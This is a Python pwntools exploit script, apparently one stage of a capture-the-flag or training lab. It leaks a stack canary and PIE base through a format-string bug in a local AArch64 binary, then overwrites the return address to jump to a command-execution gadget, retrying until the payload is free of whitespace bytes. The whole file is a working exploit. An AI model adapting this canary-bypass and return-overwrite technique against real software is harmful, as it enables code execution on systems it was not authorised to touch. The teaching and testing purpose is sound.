"""書式文字列で canary と PIE を漏らして陥落（Lv5）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def run_level5() -> bool:
    elf = ELF("./hello_aarch64_fmt", checksec=False)
    win_off = elf.symbols["gadget_exec_cmd_lv5"]

    for attempt in range(1, 31):
        io = process("./hello_aarch64_fmt")
        canary, ret = leak_fmt(io)          # 同じプロセスから漏らす
        if canary is None:
            io.close()
            continue
        pie = pie_from_ret(elf, ret)
        win = pie + win_off
        payload = b"A" * 256 + p64(canary) + p64(0) + p64(win)
        if not clean(payload[256:]):
            log.info(f"attempt {attempt}: 空白バイト混入、プロセスごとやり直し")
            io.close()
            continue
        log.success(f"canary={canary:#x} pie={pie:#x} win={win:#x} (attempt {attempt})")
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-300:])
        return stage_marker(5) in out
    return False


def run() -> bool:
    return run_level5()
